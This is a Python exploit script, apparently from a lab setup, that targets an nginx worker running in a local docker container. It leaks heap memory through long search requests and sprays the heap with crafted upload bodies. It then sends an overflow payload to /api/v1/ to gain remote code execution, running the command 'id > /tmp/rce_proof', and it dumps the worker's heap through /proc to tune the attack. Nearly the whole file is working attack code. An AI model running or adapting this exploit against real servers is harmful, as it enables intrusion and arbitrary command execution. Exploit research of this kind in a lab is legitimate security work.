import socket, struct, time, os, sys, json, subprocess

PORT = int(os.environ.get("LAB_PORT", "19323"))
HOST = "127.0.0.1"
BODY_LEN = 4000
N_SPRAY = int(os.environ.get("N_SPRAY", "8"))
N_POSTV = int(os.environ.get("N_POSTV", "24"))
N_EMPTY = int(os.environ.get("N_EMPTY", "10"))
N_PAD = int(os.environ.get("N_PAD", "2794"))
K_ESC = int(os.environ.get("K_ESC", "450"))
CMD = os.environ.get("CMD", "id > /tmp/rce_proof")
MODE = os.environ.get("MODE", "complete")
OUT = os.environ.get("DUMP_OUT", "/root/phase10_tx/c7lab/heapdump_v4.bin")
META = OUT + ".json"
CLOSE_V = os.environ.get("CLOSE_V", "0") == "1"
HOLD = float(os.environ.get("HOLD", "2"))
TARGET_HEX = os.environ.get("TARGET_HEX", "5959")
SNAP = os.environ.get("SNAP", "0") == "1"

def conn(): return socket.create_connection((HOST, PORT), timeout=5)

def send_raw(req, t=6):
    s = socket.socket(); s.settimeout(t); s.connect((HOST, PORT)); s.sendall(req); ch = []
    try:
        while True:
            d = s.recv(8192)
            if not d: break
            ch.append(d)
    except socket.timeout: pass
    s.close(); return b"".join(ch)

def warmup_leak(warm=40):
    for _ in range(warm):
        send_raw(b"GET /search/" + b"+" * 300 + b" HTTP/1.1\r\nHost:x\r\nConnection:close\r\n\r\n")
    return send_raw(b"GET /search/" + b"+" * 350 + b" HTTP/1.1\r\nHost:x\r\nConnection:close\r\n\r\n")

def up(s, body):
    s.sendall(b"POST /api/upload HTTP/1.1\r\nHost: l\r\nContent-Length: " + str(BODY_LEN + 1).encode() +
              b"\r\nConnection: keep-alive\r\n\r\n")
    time.sleep(0.002); s.sendall(body)

def make_cmd(cmd):
    p = cmd.encode() + b"\x00"
    return p + b"A" * (BODY_LEN - len(p))

def make_tiled(a, b):
    return (struct.pack("<QQQ", a, b, 0) * (BODY_LEN // 24 + 1))[:BODY_LEN]

def find_worker():
    out = subprocess.check_output(["docker", "top", "c7nginx", "-eo", "pid,cmd"]).decode()
    for line in out.splitlines():
        if "nginx: worker process" in line:
            return int(line.split()[0])
    return None

def read_heap():
    pid = find_worker()
    maps = open("/proc/%d/maps" % pid).read().splitlines()
    heap_lo, heap_hi = None, None
    for l in maps:
        p = l.split(); lo, hi = [int(x, 16) for x in p[0].split("-")]
        if len(p) > 5 and p[5] == "[heap]":
            heap_lo = lo if heap_lo is None else min(heap_lo, lo)
            heap_hi = hi if heap_hi is None else max(heap_hi, hi)
    with open("/proc/%d/mem" % pid, "rb", 0) as f:
        f.seek(heap_lo); data = f.read(heap_hi - heap_lo)
    return pid, maps, heap_lo, heap_hi, data

def snap(name):
    if not SNAP: return
    pid, maps, lo, hi, data = read_heap()
    fn = OUT + "." + name
    with open(fn, "wb") as f: f.write(data)
    with open(fn + ".json", "w") as f:
        json.dump({"pid": pid, "heap_lo": lo, "heap_hi": hi}, f)
    print("snap %s -> %s (heap %x-%x)" % (name, fn, lo, hi)); sys.stdout.flush()

def dump_heap():
    pid, maps, lo, hi, data = read_heap()
    regs = []
    for l in maps:
        p = l.split(); a, b = [int(x, 16) for x in p[0].split("-")]
        regs.append([a, b, p[1], p[5] if len(p) > 5 else ""])
    print("worker host pid:", pid)
    print("heap range: %x-%x (size %#x)" % (lo, hi, hi - lo))
    with open(OUT, "wb") as f: f.write(data)
    with open(META, "w") as f:
        json.dump({"pid": pid, "heap_lo": lo, "heap_hi": hi, "maps": regs}, f)
    print("dumped", len(data), "bytes to", OUT)

def main():
    t0 = time.time()
    resp = warmup_leak(40)
    h = resp.find(b"\r\n\r\n")
    body = resp[h + 4:].rstrip(b"\n") if h >= 0 else b""
    pre = b"Search temporarily unavailable. Query: "
    args = body[len(pre):] if body.startswith(pre) else b""
    print("[%.2f] warmup+leak done len(args)=%d" % (time.time()-t0, len(args)))
    if len(args) >= 1737:
        lr = struct.unpack_from("<Q", args, 1729)[0]
        hr = struct.unpack_from("<Q", args, 1489)[0]
        print("leak[1729]=%#x leak[1489]=%#x" % (lr, hr))
    sys.stdout.flush()
    sprays = []
    for i in range(N_SPRAY):
        s = conn(); up(s, make_cmd(CMD) if i == 0 else make_tiled(0x1111111122222222, 0x3333333344444444)); sprays.append(s)
        time.sleep(0.012)
    time.sleep(0.5)
    payload = b"A" * N_PAD + b"+" * K_ESC + bytes.fromhex(TARGET_HEX)
    a = conn()
    a.sendall(b"GET /api/v1/" + payload + b" HTTP/1.1\r\nHost:l\r\n")
    time.sleep(0.3)
    postv = []
    for _ in range(N_POSTV):
        try:
            s = conn(); up(s, make_tiled(0x1111111122222222, 0x3333333344444444)); postv.append(s)
        except Exception as e: print("postv fail", e)
        time.sleep(0.005)
    time.sleep(0.8)
    snap("postv")
    # empties: N_EMPTY conns with no data -> conn pool chunk 0x210 each at top
    empties = []
    for _ in range(N_EMPTY):
        try: empties.append(conn())
        except Exception as e: print("empty fail", e)
        time.sleep(0.01)
    guard = conn()
    time.sleep(0.1)
    # sync: force worker event loop to process pending accepts
    send_raw(b"GET /healthz HTTP/1.1\r\nHost:l\r\nConnection: close\r\n\r\n")
    time.sleep(0.2)
    snap("empties_open")
    for e in empties:
        try: e.close()
        except Exception: pass
    time.sleep(0.3)
    snap("empties_closed")
    # Y: partial request line (incomplete, no CRLF) -> single rpool chunk at top (C)
    y = conn()
    y.sendall(b"GET /api/v1/ HTTP/1.1")
    time.sleep(0.15)
    snap("y")
    # v: victim held POST tiled
    v = conn(); up(v, make_tiled(0x1111111122222222, 0x3333333344444444))
    time.sleep(0.4)
    snap("v")
    print("[%.2f] parked; sprays=%d postv=%d empties=%d" % (time.time()-t0, len(sprays), len(postv), len(empties))); sys.stdout.flush()
    y.close()
    time.sleep(0.25)
    snap("yclose")
    a.sendall(b"X-Delay:60\r\nConnection:close\r\n\r\n")
    print("[%.2f] a completed" % (time.time()-t0)); sys.stdout.flush()
    time.sleep(0.9)
    if MODE == "complete":
        dump_heap()
    if CLOSE_V:
        v.close()
        print("[%.2f] v closed" % (time.time()-t0)); sys.stdout.flush()
        time.sleep(0.6)
        r = subprocess.run(["docker", "exec", "c7nginx", "bash", "-c", "ls -la /tmp/rce_proof 2>&1; cat /tmp/rce_proof 2>&1"], capture_output=True)
        print("PROOF:", r.stdout.decode(errors="replace").strip())
    time.sleep(HOLD)
    for s in sprays + postv + empties + [guard, a, v]:
        try: s.close()
        except Exception: pass

if __name__ == "__main__":
    main()
